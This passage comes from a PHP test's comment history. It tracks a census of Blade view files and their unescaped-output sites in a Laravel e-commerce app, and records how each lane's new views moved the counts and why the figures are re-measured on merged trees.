           2026-12-02" AND THAT WAS WRONG:** the route-inventory lane measured that they arrived in
           two commits that are ANCESTORS of the integration tip this correction was made on, so
           they predate the day's merges entirely. The four files named below are right -- they
           were derived from the diff since the figure was set, which is the correct question --
           but the attribution of WHEN was not, and the whole purpose of this note is to send the
           next reader to the right commit. So, so
           `bladeFiles` goes 1370 -> 1374 and `scannableFiles` does NOT move: they are
           `components/ss/announcement-audience-field`, `features/index`,
           `platform/release_notes` and `release_notes/index`. I measured ALL SIX figures this
           file asserts, not just the one it reported -- it fails on the first assertion, so
           the other five were unverified, and the note above records the integrator making
           exactly that mistake once already. Measured: scannableFiles 500, sites 2356,
           unsafe 377, safe-by-shape 1979, Form::/Html:: 1883, inventory 377 -- all unchanged,
           so the four new files are clean rather than merely undisposed.

           A FIFTH ARRIVED AND REDDENED THE BLOCKING UNIT SUITE: 1374 -> 1375.
           `resources/views/vendor/marketing/appointments/index.blade.php`, in `7950036ce`
           ("Review fixes on the marketing-module inventory"), which is the P1-SEC-96 commit --
           so a slice whose whole subject was an unescaped print left this census stale, and the
           red was still sitting on the base branch a day later. It is NOT an ancestor of
           `d64973266`, the commit that set 1374, so it is genuinely drift rather than a
           mis-attribution of the kind the note above records twice.
           ONE FILE BROKE THREE UNIT GATES AT ONCE, which is the part worth carrying: it is the
           P1-SEC-75 VERBATIM override of a vendored Marketing screen, and `BreadcrumbContractTest`
           and `IconOnlyControlNameTest` went red on the same file -- the defects were always in
           the VENDORED markup, and copying it into `resources/views/` is what first exposed it to
           the host's design ratchets. Attributed by
           `git log --diff-filter=A` rather than by guessing at the day's merges, which is the
           mistake the note above records twice. It holds ZERO `{!!` prints, verified directly and
           not inferred from the other figures -- and that distinction is this comment's own
           standing warning arriving again: this method fails on the FIRST assertion, so the five
           figures below it were never evaluated on the failing run and could not have been read
           off it. They were measured by making this one-figure edit and running the method to
           completion: scannableFiles 500, sites 2356, unsafe 377, safe-by-shape 1979,
           Form::/Html:: 1883, inventory 377 -- all unchanged, so the fifth file is clean rather
           than merely undisposed.

           A SIXTH ARRIVED IN A MERGE AND NOT IN ANY LANE: 1375 -> 1376.
           `resources/views/platform/official_site_link.blade.php`, added by `9ce4779d8`
           ("P03-C-02: link the platform front door to the official Store Syria site") on the
           l4-front lane, attributed with `git log --diff-filter=A` as the note above requires.
           NEITHER LANE COULD HAVE SEEN THIS RED, which is what makes it worth a paragraph:
           l6-sec set 1375 correctly for its own tree, l4-front's count was correct for ITS
           tree, and 1376 is true only of the two together -- so the failure exists exclusively
           in the integration, the third time this file has recorded that shape. A lane running
           a complete green suite is therefore not evidence about this figure.
           It holds ZERO raw prints, verified by reading the whole file rather than inferring it
           from the other figures: its only `{{--` match is its own comment delimiter, and all
           five prints are `{{ }}` through `__()`. The five figures below were re-measured to
           completion on the merged tree after this one-figure edit, exactly as the paragraph
           above prescribes, because the method still fails on the FIRST assertion and a reader
           cannot read them off a failing run: scannableFiles 500, sites 2356, unsafe 377,
           safe-by-shape 1979, Form::/Html:: 1883, inventory 377 -- all unchanged. 14 passed,
           4068 assertions.

           AND A THIRD COPY OF THE FIGURE WAS CHECKING THE SECOND AGAINST A NUMBER NEITHER OF THEM
           MEASURED, found independently by the l1-mkt lane while this was being corrected. The
           PROSE MAP at the foot of this method asserted that the docblock and the J43 report still
           contained `1,370`, and they did -- so the ratchet whose whole purpose is to keep the
           prose honest was itself keyed on a stale literal and passed, FOUR behind the assertion
           above it. `d64973266`, titled "Three census figures, all re-measured in full rather than
           one at a time", moved the integer and left the map. A duplicated figure is only safe if
           something checks it, and here the checker was the stale copy. The map is now built from
           the measurements taken in THIS method, so the third copy is gone rather than re-pointed
           and the prose is the only thing left to edit.

           AN EIGHTH MOVE, 1,385 -> 1,386, AND IT IS THE CENSUS-READS-COMMENTS TRAP RATHER THAN
           A NEW FILE'S CONTENT. `CUST-005` added ONE first-party view,
           `resources/views/front_end/common/product/reviews.blade.php` -- the shopper's per-review
           list on the storefront product page. It holds ZERO raw prints, and its FIRST draft
           measured as holding one: its own docblock carried the sentence "the raw echo form must
           never appear in this file" WITH the delimiters spelled out, and this census is a text
           scan over Blade sources, so the prose forbidding the construct registered as the
           construct. CLAUDE.md §3's instruction is to reword the comment rather than add the file
           to an exception list, and that is what was done -- the view now names the form in words.
           All five other figures re-measured to completion in one pass on the reworded tree:
           scannableFiles 500, sites 2,356, unsafe 377, safe-by-shape 1,979, Form::/Html:: 1,883 --
           every one unchanged, which is also the evidence that the view is clean rather than
           merely undisposed.

           A SEVENTH MOVE, 1,381 -> 1,385, ACROSS TWO LANES AND SETTLED ONLY IN THE MERGE.
           TWO lanes added Blade files to the same base and each was right about its own tree:
           the returns lane measured 1,382 for ONE view
           (`resources/views/order/partials/exchange-record.blade.php`, RET-003/RET-004's
           read-only record of the exchanges held against an order; zero raw prints, every
           interpolation `{{ }}`, figures through `number_format()`, labels through `__()`),
           and the channels lane measured 1,384 for THREE. Neither number is true of the
           merged tree and NEITHER WAS ADDED TO THE OTHER: 1,385 was measured by calling
           `Census::bladeFiles()` on the merged checkout, because a sum is only right when
           the two sets are disjoint and nothing here had checked that they were. The sum
           happened to agree this time; the measurement is the fact. This is the second time
           this figure has been settled in a merge rather than in a lane, and the first time
           THREE numbers were simultaneously correct and wrong.

           The three channel views, `P04-CH-01`'s merchant-facing surface: the three views of the merchant
           sales-channel screen (`resources/views/channels/{index,rules,unavailable}.blade.php`,
           `P04-CH-01`'s merchant-facing surface). ZERO raw prints in all three, verified by
           grepping each file for `{!!`, `<?=` and `<?php echo` rather than inferred from the
           other figures -- which is this comment's own standing warning, because the method
           fails on the FIRST assertion and the five figures below it were never evaluated on
           the failing run. Re-measured to completion after this one-figure edit:
           scannableFiles 500, sites 2356, unsafe 377, safe-by-shape 1979, Form::/Html:: 1883,
           inventory 377 -- all unchanged, so the three views are clean rather than merely
           undisposed. The screen prints every merchant-supplied value through `{{ }}` and takes
           its store from `MerchantChannelAccess::storeIdFor()` rather than from request input.

           AN EIGHTH MOVE, IN THE SAME MERGE, WHICH IS WHY THIS FIGURE IS MEASURED AND NOT
           SUMMED. Lane f-mkt added two more views to the same base and recorded 1,383 for
           them; the three readings 1,382, 1,384 and 1,383 were each true of their own tree
           and none is true of this one. The lane's own paragraph follows verbatim, because
           its verification of those two files is the evidence and is not reproducible from
           the number.

           A SEVENTH, AND THE FIRST THAT IS A PAIR: 1381 -> 1383.
           `resources/views/marketing/overview.blade.php` and
           `resources/views/marketing/_marketing_link.blade.php`, the two first-party views of
           `MKT-001`'s marketing overview screen, written on the f-mkt lane.
           `git log --diff-filter=A` CANNOT ATTRIBUTE THESE, and saying so is the point: both files
           are still uncommitted in the lane's own tree at the moment of this edit, a case the
           attribution rule above does not cover because every earlier entry was reconstructing a
           file somebody else had already landed. The attribution is therefore the slice that wrote
           them, named here, rather than a sha that does not exist yet -- and a reader who finds no
           `9ce4779d8`-shaped answer for these two has read this correctly rather than found a gap.
           Both hold ZERO raw prints, verified by reading each file whole rather than inferring it
           from the other figures: thirteen prints between them, every one `{{ }}`, eleven through
           `__()` and the other two a `route()` and `{{ $capability['icon'] }}`, which prints the
           `icon` entry of a row of `App\Support\Marketing\MarketingSection::CAPABILITIES` -- a
           first-party class constant, so it is escaped belt-and-braces rather than dispositioned.
           The five figures below were re-measured to completion after this one-figure edit, for the
           reason both paragraphs above give: this method fails on its FIRST assertion, so nobody can
           read them off the failing run. scannableFiles 500, sites 2356, unsafe 377, safe-by-shape
           1979, Form::/Html:: 1883, inventory 377 -- all unchanged, which is what makes the two
           files CLEAN rather than merely undisposed. Neither holds a raw print to dispose of.
           1385 -> 1387 MEASURED ON THE MERGED TREE by the integrator, which is the half the
           paragraph above could not supply: the lane correctly left the figure alone and wrote
           the attribution, because a lane that sets a shared census figure from its own tree
           sets it to a number the merged tree never had. The two views it names are the whole
           delta -- confirmed against the MERGE BASE, not against ours, since a two-headed diff
           reports four views this merge keeps as deletions and would have made the arithmetic
           read -2. The five figures below are unchanged on the merged tree too, re-measured
           here rather than carried over. */
        /* 1,387 AND 1,387 WERE THE SAME NUMBER FROM DIFFERENT TREES, WHICH IS THE TRAP A SUM
           WALKS INTO [2026-12-05, the `c-inv` merge]. Both lanes added SIX views to a base of
           1,381, so both asserted 1,387 -- agreeing figures that agreed about nothing, since the
           two sets of six are disjoint. The merged tree holds 1,393, measured. AN INTEGRATOR WHO
           SAW THE TWO SIDES MATCH AND CONCLUDED THERE WAS NOTHING TO RESOLVE WOULD HAVE SHIPPED A
           FIGURE SIX SHORT, and git would not have called it a conflict at all had the two lanes
           touched different lines. Lane C-INV's six: the stock-levels screen, the warehouse
           transfer form, the follow-up centre, the two order-edit partials and the cart
           line-availability partial. The f-mkt lane's two and the channel lane's four are named
           in the paragraphs above. The five figures below were re-measured on the merged tree in
           the same run and none moved. */
        /* 1,393 -> 1,394 [2026-12-05, the `m-reviews` merge]: the shopper's per-review list,
           `front_end/common/product/reviews.blade.php`. The lane's own reading was 1,386 and
           it was right about its tree; this is the merged one. ITS FINDING ON THAT FILE IS THE
           ONE TO CARRY: the view's first draft measured as holding a raw print because its
           docblock said the raw echo form must never appear in it, with the delimiters spelled
           out -- so the sentence FORBIDDING the construct counted as the construct, in a census
           that is a text scan over Blade sources. It was fixed the way CLAUDE.md prescribes,
           by rewording the comment to name the form in words, not by adding the file to an
           exception list. */
        /* AN EIGHTH MOVE, AND THE FIRST IN WHICH FIVE OF THE SIX FIGURES MOVED TOGETHER
           [2026-12-05, `PRD-003` / `PRD-006`]: product collections and per-product customisations
           add FIVE first-party Blade files, and unlike every rise recorded above THREE of them
           hold raw prints, so this is the first entry where the lane could not write "the other
           five did not move". ALL SIX were measured in one pass by calling the census helper on
           this tree -- the mistake this comment records four times is reading them off successive
           failing runs, and the method stops at the FIRST failing assertion, so a lane that edits
           only this line never sees the other four:

             bladeFiles      1,385 -> 1,390   the five views of the two screens
             scannableFiles    500 ->   503   `product_collection/{edit,_form}`, `product_customisation/index`
             sites           2,356 -> 2,379   +23
             unsafe            377 ->   377   UNCHANGED, which is the claim worth making
             safe by shape   1,979 -> 2,002   +23, the same 23
             Form::/Html::   1,883 -> 1,906   +23, the same 23 again

           THE THREE +23s BEING THE SAME 23 IS THE EVIDENCE, not a coincidence worth leaving
           implicit: every raw print these screens add is a `{!! Form::… !!}` call, dispositioned
           by shape as `laravelcollective/html: values and attributes through e()`, measured per
           site through `Census::safeReason()` rather than inferred from the unsafe total staying
           still. So the inventory needs no new entry and no new disposition was taken. The forms
           are built with the collective builder for the same reason the rest of the merchant admin
           is -- it escapes values and attributes -- and the only interpolations outside it are
           `{{ }}`: a collection name, a product name, a customisation label, a colour swatch's
           value, all merchant-written and all escaped.

           1,390 AND 1,394 WERE EACH ONE TREE'S READING; THE MERGED TREE HOLDS 1,399, measured.
           AND THE WAY THAT WAS NEARLY MISSED IS THE MOST IMPORTANT LINE IN THIS PARAGRAPH: the
           merge that spliced this very comment in left it UNCLOSED, so FIVE of the six integer
           assertions below spent a run inside a comment -- syntactically valid, reported as
           passing, measuring nothing. `php -l` was clean and the test was green on those five.
           The only instrument that noticed was the DERIVED PROSE RATCHET at the foot of this
           method, which re-measures `bladeFiles()` itself rather than trusting the literal
           above, and which exists because this file's own history records that a duplicated
           figure is only safe if something checks it. It was added to stop prose drifting from
           an assertion; it caught an assertion that had stopped existing. The dead code was
           found with `token_get_all()`, which is the only way to ask that question -- a grep
           for the assertion finds it present and a lint finds the file valid.

           A NINTH MOVE, SETTLED IN THIS MERGE AND NOT IN EITHER LANE. The a-price lane
           added two views to an older base and recorded 1,383 for them; this tree already
           stood at 1,399, so NEITHER number is true here and neither was added to the other.
           The figure below was measured by calling `Census::bladeFiles()` on the merged
           checkout, and so were all five figures under it -- the a-price lane's paragraph
           asserts its two views moved none of them, which is a claim about ITS tree and is
           re-measured here rather than inherited. The lane's own paragraph follows verbatim,
           because its reading of those two files is the evidence and is not reproducible
           from the number. */

        /* 1,381 -> 1,383 on 2026-12-04 (`PRICE-004`/`PRICE-005`/`PRICE-006`, owner ruling `J18`):
           `resources/views/setting/discount_setting.blade.php`, the merchant's discount-stacking
           rule, and `resources/views/product/partials/price_explanation.blade.php`, the price
           breakdown in the product quick preview. NEITHER holds a raw print -- checked by reading
           both, not assumed: every interpolation is `{{ }}`, the two `Form::` calls return
           `Htmlable` and are escaped-safe, and the only `{{--` matches are the files' own comment
           delimiters -- so the other five figures did NOT move: 500, 2,356, 377, 1,979, 1,883. */

        /* A TENTH MOVE, AND THE THIRD CONSECUTIVE ONE SETTLED IN A MERGE RATHER THAN IN A LANE.
           TWO lanes each measured 1,402 from DIFFERENT bases and neither number is true here:
           the q-comm lane went 1,399 -> 1,402 on three views, this tree already stood at 1,401
           having taken two views from the a-price lane, and 1,401 + 3 is neither of the figures
           either lane recorded. The figure below was measured by calling `Census::bladeFiles()`
           on THIS merged checkout, and so were all five figures under it -- each lane's claim
           that its own views moved none of the other five is a claim about ITS tree and is
           re-measured here rather than inherited. Both lanes' paragraphs are kept verbatim
           above and below, because their reading of those five files is the evidence and is not
           reproducible from the number. The pattern is now worth naming: a lane CANNOT state
           this figure correctly, because it is a property of the integrated tree. */

        /* THE q-comm LANE'S OWN PARAGRAPH, KEPT VERBATIM. It called this the ninth move and the
           only figure that moved, which was true OF ITS TREE and is not true of this one -- the
           note above is the merged measurement. Its reading of the three files is the evidence.
           [2026-12-05, `PRD-005` and section 04-D
           bullet 10, one lane]: THREE first-party Blade files --
           `resources/views/product_complement/index` (the merchant's complementary-products
           screen), `resources/views/front_end/pages/complementary-products` (the storefront
           section that prints them) and `resources/views/reports/delivery_performance` (the
           carrier-performance report). NONE holds a raw print -- read, not inferred: every
           interpolation in all three is `{{ }}`, a `trans_choice()` or a
           `<x-ss.*>`/`<x-product-card>` component attribute, and the only `{{--` matches are
           their own comment delimiters. ALL SIX were re-measured in ONE pass on this tree by
           calling the census helpers directly, which is the discipline the entry above records
           having to learn four times, and five did not move:

             bladeFiles      1,399 -> 1,402   the three views named above
             scannableFiles    503 ->   503   UNCHANGED
             sites           2,379 -> 2,379   UNCHANGED
             unsafe            377 ->   377   UNCHANGED
             safe by shape   2,002 -> 2,002   UNCHANGED
             Form::/Html::   1,906 -> 1,906   UNCHANGED

           NONE OF THE THREE ADDS A `Form::` SITE, which is why the 1,906 did not move either and
           is worth stating rather than leaving to an unchanged total. The merchant screen builds
           its two forms as plain HTML rather than with the collective builder -- the reorder
           form's inputs are `<input type="number">` with `{{ }}` values and the remove forms
           carry nothing but `@csrf` and `@method('DELETE')`. The storefront section renders each
           suggestion through the SAME `<x-product-card>` every other storefront grid uses, so it
           introduces no new print of a product's own fields at all. The report screen's only
           control is the shared `<x-ss.analytics-period-filter>` component, which already
           existed and is counted where it lives. */


        /* AN ELEVENTH MOVE, AND THE FOURTH CONSECUTIVE ONE SETTLED IN A MERGE RATHER THAN IN A
           LANE -- which is now the rule rather than the exception, and the reason the paragraph
           above says a lane CANNOT state this figure. The q-comm/integration side of this merge
           stood at 1,404 and the s-front lane measured 1,402 from a base that did not carry
           q-comm's three views; 1,404 + s-front's one view is the only arithmetic either side
           could have done, and it is NOT what was relied on here. All six figures below were
           re-measured in ONE pass by calling the census helpers on THIS merged checkout, and
           the measurement is: 1,405 / 503 / 2,379 / 377 / 2,002, with `Form::`/`Html::` at
           1,906 -- so s-front's one view is the only figure that moved and the other five did
           NOT. That the arithmetic would have given the same answer this time is luck and not
           method: it gave the WRONG answer at the q-comm merge three commits ago, which is why
           it was not used. Both
           lanes' paragraphs are kept verbatim, above and below, because their READING of their
           own files is the evidence and is not recoverable from the number. */
        /* 1,401 -> 1,402 on 2026-12-05 (lane S-FRONT, the `P03-MP-01`/`GAP-117` merchant-facing
           residual): ONE first-party view, `resources/views/setting/partials/storefront_visibility`
           `.blade.php`, the SEO tab's read-only statement of what the store publishes. ZERO raw
           prints, and established TWO ways rather than inferred from the other five standing still:
           the whole file was read -- every interpolation is the escaped form, every URL sits in a
           `dir="ltr"` element, and its only Blade-comment opener matches are its own delimiters --
           and `Census::scannableFiles()` does not list it, which is this census's own answer to the
           same question. ALL SIX figures were re-measured in ONE pass by calling the helper on this
           tree, not read off successive failing runs: 1,402 / 503 / 2,379 / 377 / 2,002, with
           `Form::`/`Html::` at 1,906 -- so the other five did NOT move.

           AND THE COMMENT ABOVE IS WORDED THE WAY IT IS FOR THE REASON THE `CUST-005` ENTRY IN THE
           J43 REPORT RECORDS. This census is a text scan over Blade sources and this file is not a
           Blade source, so a comment here is harmless -- but the view's own docblock is not, and its
           first draft would have counted as a site had it spelled the raw form out while forbidding
           it. The view names the construct in words instead. */
/*
           1,399 -> 1,400 on 2026-12-05, lane P-MKT2 / `MKT-001` (d): ONE first-party view,
           `resources/views/coupon/_redemption_coverage.blade.php`, the sentence that states what
           the coupon list's new `Redemptions` column counts. ZERO RAW PRINTS -- checked by reading
           the whole file and by asking `scannableFiles()`, not inferred from the other figures:
           every interpolation is `{{ }}`, over `MetricCaveat::message()` and `__()`, and the only
           comment-delimiter matches are its own. ALL SIX figures were re-measured in ONE pass on
           this tree by calling the helpers directly -- 1,400 / 503 / 2,379 / 377 / 2,002 -- rather
           than read off successive failing runs, which is the mistake this cell records four
           times. The five others did not move. */

        /* A TWELFTH MOVE, AND THE FIRST ONE THIS FILE RECORDS WITHOUT MOVING THE FIGURE.
           Lane P-MKT2's paragraph follows verbatim -- its READING of its own view is the
           evidence and is not recoverable from a number -- but its figure of 1,400 is NOT
           taken, and 1,405 is NOT raised to 1,406 either. Both would be arithmetic: the
           lane measured 1,399 -> 1,400 on a base that carried neither q-comm's three views,
           nor a-price's two, nor s-front's one, and the paragraph three entries above states
           the rule this follows -- a lane CANNOT state this figure, because it is a property
           of the integrated tree. SO THIS ASSERTION IS EXPECTED RED ON THIS BRANCH, by
           instruction, and the delta is handed to the integrator to re-measure in ONE pass
           on the merged checkout rather than guessed here. MEASURED ON THIS BRANCH for the
           hand-off, by calling the helpers directly and not read off a failing run:
           bladeFiles 1,406 / scannableFiles 503 / sites 2,379 / unsafe 377 / safe 2,002 /
           `Form::`-`Html::` 1,906 -- i.e. the one new view and nothing else. */
        /* A THIRTEENTH MOVE, SETTLED IN THE EIGHT-LANE INTEGRATION OF 2026-12-05, AND IT IS THE
           FIRST ONE IN THIS CELL WHERE MORE THAN THE FILE COUNT MOVED AND THE INVENTORY STILL DID
           NOT. Lanes A, B, C, D, F, G, H, I and J merged onto one branch; `+2` Blade files arrived
           (`front_end/pages/partials/return-window.blade.php` from the return window, and one from
           lane H's recovery of lane P) and ONE existing file that already held a raw print gained
           another.

           MEASURED IN ONE PASS, with the SAME reader this test uses -- a throwaway probe class
           calling `Census::sites()`, `unsafeByShape()`, `bladeFiles()` and `scannableFiles()` with
           `sourceWithoutComments()`, run once and then deleted -- NOT read off successive failing
           runs, which is the mistake the four entries below record, and NOT by adding the lanes'
           reported deltas, which is the arithmetic the entry three above proves wrong:

                bladeFiles      1,405 -> 1,407
                scannableFiles    503 ->   503   UNCHANGED
                sites           2,379 -> 2,380
                unsafe            377 ->   377   UNCHANGED
                safe by shape   2,002 -> 2,003
                Form::/Html::   1,906 -> 1,907

           THE TWO UNCHANGED FIGURES ARE THE INFORMATIVE ONES, and both were taken from the pass
           rather than inferred. `unsafe` standing still while `sites` rises means the one new site
           is SAFE BY SHAPE, and `Form::`/`Html::` rising by exactly one says which shape it is --
           so `self::INVENTORY` needs no new entry and the equality below holds for the right
           reason rather than by luck. `scannableFiles` standing still at 503 while two Blade files
           arrive is this census's own answer to "do the new views print raw at all": they do not.
           A first draft of this paragraph had the lanes' own figures summed; they disagreed with
           the pass, because three of the nine lanes measured on bases that did not carry each
           other's views. The pass is the oracle. */
        /* 1,408 -> 1,409 ON 2026-12-05 [`P04-COD-01`]: ONE new view,
           `resources/views/order/partials/cod-collection.blade.php`, the merchant's
           cash-collection card. IT HOLDS ZERO RAW PRINTS -- checked rather than assumed, which is
           what this file's own history says to do -- so `sites`, `unsafe`, `safe by shape` and the
           `Form::`/`Html::` figure did NOT move and the inventory below needs no entry. */
        /* 1,409 -> 1,411 ON 2026-12-05 (LATE NIGHT) [`J62` merchant bundle composer]: TWO new
           views, `resources/views/product_bundle/index.blade.php` and its
           `pricing_rule.blade.php` include. BOTH HOLD ZERO RAW PRINTS -- checked rather than
           assumed, and `scannableFiles` standing still at 503 is this census's own confirmation of
           it -- so `sites`, `unsafe`, `safe by shape` and the `Form::`/`Html::` figure did NOT move
           and the inventory below needs no entry. The composer's two forms are written as plain
           `<form method="POST">` rather than `Form::open()`, which is why the `Form::`/`Html::`
           figure is unchanged where the complementary-products screen beside it moved it. */
        /* 1,412 -> 1,413 ON 2026-12-06 [`INV-006` the backorder policy]: ONE new view,
           `resources/views/backorder_policy/index.blade.php`, the store's default choice and the
           promised date per product. IT HOLDS ZERO RAW PRINTS -- checked rather than assumed -- so
           `sites`, `unsafe`, `safe by shape` and the `Form::`/`Html::` figure did NOT move and the
           inventory below needs no entry. Its forms are plain `<form method="POST">` rather than
           `Form::open()`, and every label, badge and date it prints goes through `{{ }}`. */
        /* 1,411 -> 1,412 ON 2026-12-06 [`PRD-002` merchant product templates]: ONE new view,
           `resources/views/product_template/index.blade.php`, the merchant's template list and
           editor. IT HOLDS ZERO RAW PRINTS -- checked rather than assumed, and `scannableFiles`
           standing still at 503 is this census's own confirmation of it -- so `sites`, `unsafe`,
           `safe by shape` and the `Form::`/`Html::` figure did NOT move and the inventory below
           needs no entry. Its forms are plain `<form method="POST">` rather than `Form::open()`,
           which is why the `Form::`/`Html::` figure is unchanged, and the two selects it renders
           print every option through `{{ }}`. */
        /* 1,413 -> 1,414 ON 2026-12-06 [`INV-002` reserved stock]: ONE new view,
           `resources/views/stock_hold/index.blade.php`, the live holds a merchant can see and end
           plus what is free to reserve. IT HOLDS ZERO RAW PRINTS -- checked rather than assumed,
           and `scannableFiles` standing still at 503 is this census's own confirmation of it -- so
           `sites`, `unsafe`, `safe by shape` and the `Form::`/`Html::` figure did NOT move and the
           inventory below needs no entry. Its three forms are plain `<form method="POST">` rather
           than `Form::open()`, and every product name, holder reference and note it prints goes
           through `{{ }}` -- which matters more here than usual, `holder_id` and `note` being free
           text a merchant types. */
        /* 1,411 -> 1,414 ON 2026-12-06 [`INV-008` storefront leg]: TWO new views,
           `resources/views/front_end/sections/order_shipments.blade.php` and
           `order_shipment_summary.blade.php`, the shopper's parcel card and the order list's
           one-line summary. BOTH HOLD ZERO RAW PRINTS -- checked rather than assumed, which is what
           this file's own history says to do, and `scannableFiles` standing still at 503 is this
           census's own confirmation of it -- so `sites`, `unsafe`, `safe by shape` and the
           `Form::`/`Html::` figure did NOT move and the inventory below needs no entry. Neither
           view carries a form at all: the shopper's parcels are a READ, and the only control on the
           storefront order screens that acts on a shipment is the merchant's, on their own page. */
        /* 2026-12-06, ORD-008: 1,413 -> 1,414. ONE new Blade, `order/pick-list.blade.php`, the wave
           pick list document. It carries NO raw print -- the barcode is a base64 PNG data URI in an
           `<img src>` through `{{ }}`, chosen over `getBarcodeSVG()` precisely so this census needs
           no inventory entry (`App\Support\Orders\BarcodeImage` records that reasoning, and
           `Ord008PickListDoorTest::test_the_document_renders_an_escaped_barcode_and_adds_no_raw_print`
           asserts it on the comment-stripped source). So `sites`, `unsafe`, `safe by shape` and the
           `Form::`/`Html::` figure did NOT move and the inventory below needs no entry -- and
           `scannableFiles` standing still at 503 is this census's own confirmation of that.
           A LESSON FROM THAT FILE'S HEADER, recorded here because the next person to add a Blade
           will meet it: the header's FIRST DRAFT spelled the unescaped directive out while
           explaining that the file does not use one, and that prose alone moved `scannableFiles`
           to 504 -- the pre-filter reads RAW source, so a sentence saying "no raw print here" is
           counted as one. The stripped census saw nothing either way. The wording was changed
           rather than the figure: a shared number in a shared test is not worth spending on a
           sentence. CLAUDE.md's census-reads-comments trap, inside the comment warning about it. */
        /* 1,414 -> 1,417 ON 2026-12-06 [INTEGRATION, mendel]: the figure is MEASURED on the
           merged tree, not summed from the branches. Two lanes each arrived claiming 1,414 from
           three different new views apiece -- an honest value for each branch and wrong for the
           merge -- and both notes are kept above because they describe different files. The
           measured total agrees with 1,411 + 3 + 3, which is a cross-check and not the source.
           `scannableFiles` stayed at 503 across all six views, so `sites`, `unsafe`, `safe by
           shape` and the `Form::`/`Html::` figure did not move and the inventory needs no entry.
           THE RULE FOR THE NEXT MERGE: re-derive every literal in this file by running it. Do not
           add a branch's delta to another branch's total -- three lanes reported three different
           values for one census today, every one measured against a different tree. */
        /* 1411 -> 1412 on 2026-12-06 [`CHAN-004`]: `resources/views/channels/imports.blade.php`,
           obligation 4's merchant screen. It prints a channel's own strings -- a SKU, a product
           title, an order reference, a shop name -- which are THIRD-PARTY text, and every one of
           them goes through Blade `{{ }}`. So `sites`, `unsafe` and `safe by shape` do NOT move
           and the inventory below needs no entry: the file adds no raw print at all. */
        /* 1,417 -> 1,425 ON 2026-12-06, AND +8 WHERE I EXPECTED +1 -- THE MISS IS THE LESSON.
           The channels lane's note above accounts for ONE new view. The other SEVEN came in with the
           marketing lane, whose merge I verified by running `tests/Feature/Tenancy` and
           `tests/Unit/Governance` -- neither of which looks at a repo-wide Blade file count -- so
           seven views landed uncounted and this figure was wrong on the integration head until the
           NEXT merge happened to run this file. That is exactly the broadcast another lane made an
           hour earlier after finding the same census red by three of its own views: ADDING A VIEW IS
           CHEAP AND THIS CENSUS TAKES TWO SECONDS. It is now in my per-merge set, not just the
           tenancy and governance gates. Measured, not summed: 1,425 is what
           `Census::bladeFiles()` reports on this tree, and the other five figures were re-measured
           in the same run rather than assumed to have held. */
        /* 1,411 -> 1,419 ON 2026-12-06 [LANE G, `MKT-001`/`MKT-003`/`MKT-005`/`MKT-006` marketing]:
           EIGHT new views -- `emails/marketing-campaign`, `emails/recovery-nudge`,
           `marketing/campaigns/{create,index,show}`, `marketing/loyalty/index`,
           `marketing/promotions/index`, `marketing/referrals/index`. TWO of the eight hold a raw
           print, so `scannableFiles` moved 503 -> 505 and `sites` 2,380 -> 2,382 with them:
           `emails/marketing-campaign.blade.php` and `marketing/campaigns/show.blade.php`, each one
           `{!! nl2br(e($body)) !!}` -- the merchant's own campaign text, ESCAPED FIRST and then
           given its line breaks, which is the canonical safe-by-shape form. So `unsafe` did NOT
           move (377) and the inventory below needs no entry, while safe by shape rose 2,003 ->
           2,005. The `Form::`/`Html::` figure is unchanged at 1,907: all eight views are plain
           HTML forms rather than `Form::open()`.

           THESE EIGHT WERE UNCOUNTED FOR A DAY, which is the thing worth recording rather than the
           figures. They landed at an integration merge and this census was not run; the head was
           wrong until a later merge happened to run it. THE ASYMMETRY THAT MAKES IT WORSE:
           `scannableFiles()` matches the raw-print delimiters with COMMENTS STILL IN, while
           `sites()` reads comment-stripped source -- so a Blade comment that merely MENTIONS
           `{!! !!}` moves the FILE figure and no site figure at all. And PHPUnit stops at the
           first failed assertion, so a wrong file figure leaves the three below it unevaluated and
           the failure says nothing about whether a real raw print appeared. All five were measured
           together here before any was edited. */
        /* 1,425 -> 1,426 AT LANE G's MERGE [2026-12-06, `MKT-002`]: ONE new view,
           `resources/views/marketing/promotions/index.blade.php`. The other seven marketing views were
           already counted here -- they arrived at an earlier merge and the note above records that
           they went uncounted for a day -- so this is a +1 and not a +8, which is why the figure was
           re-derived by RUNNING the census rather than by trusting either the branch's note or mine.
           The branch's own prose says 1,411 -> 1,419 against its base; that is honest for its tree and
           is kept above whole. */
        /* 1,411 -> 1,414 ON 2026-12-06 [`P01-LEDGER-SEC-32` and `P01-F7`]: THREE new views, and
           ALL THREE WERE THE SAME LANE'S -- `resources/views/domain_verification/index.blade.php`
           and `resources/views/superadmin/host_claims.blade.php` arrived with the host-claim slice
           and LEFT THIS CENSUS RED, found two commits later by the lane that had broken it while
           checking its NEXT change. That is the census-breaks-in-somebody-else's-file shape
           `CLAUDE.md` records, caught here only because the third view
           (`resources/views/superadmin/security_log.blade.php`, the operator's security log) was
           checked against this file before being committed. The lesson is the one the Blade total
           exists to teach: a view is not a self-contained addition.
           ALL THREE HOLD ZERO RAW PRINTS -- checked rather than assumed, and `scannableFiles`
           standing still at 503 is this census's own confirmation of it, so `sites`, `unsafe`,
           `safe by shape` and the `Form::`/`Html::` figure did NOT move and the inventory below
           needs no entry. All three print through `{{ }}` only; the security log prints log
           messages and JSON context, which is the content most tempting to render raw and is
           deliberately escaped. */
        /* 1,426 -> 1,429 AT LANE M's MERGE [2026-12-06]: THREE new views, and this is the SIXTH
           time this row moved in one day. `resources/views/domain_verification/index.blade.php`,
           `resources/views/superadmin/host_claims.blade.php` and
           `resources/views/superadmin/security_log.blade.php`. The arriving branch declared
           1,411 -> 1,414 against ITS base: its +3 and the +3 measured here AGREE, which BRACKETS
           the reading rather than summing it -- 1,426 + 3 would have been right by luck and wrong
           as method. Lane M's own note records that two of the three LEFT THIS CENSUS RED on its
           branch and were found two commits later by the lane that had broken it, while checking
           its NEXT change; that note is kept below whole. All three hold ZERO raw prints, which is
           why the four figures under this one did not move -- measured in the same pass, not
           inferred from this row standing still. */
        /* 1,417 -> 1,418 ON 2026-12-06 [`INV-003`, lane B]: ONE new view,
           `resources/views/inventory/history.blade.php`, the merchant-facing read of the stock
           movement record. **THE OTHER FOUR FIGURES DID NOT MOVE AND THAT IS MEASURED RATHER THAN
           ARGUED:** the file's RAW bytes hold no `{!!`, no `<?=` and no `<?php echo`, so it never
           reaches `scannableFiles` (503) and cannot contribute a site (2,380), a disposition (377)
           or a safe-by-shape print (2,003). It prints every value through `{{ }}`, which is the
           whole point on a screen whose content is a merchant's own note text.
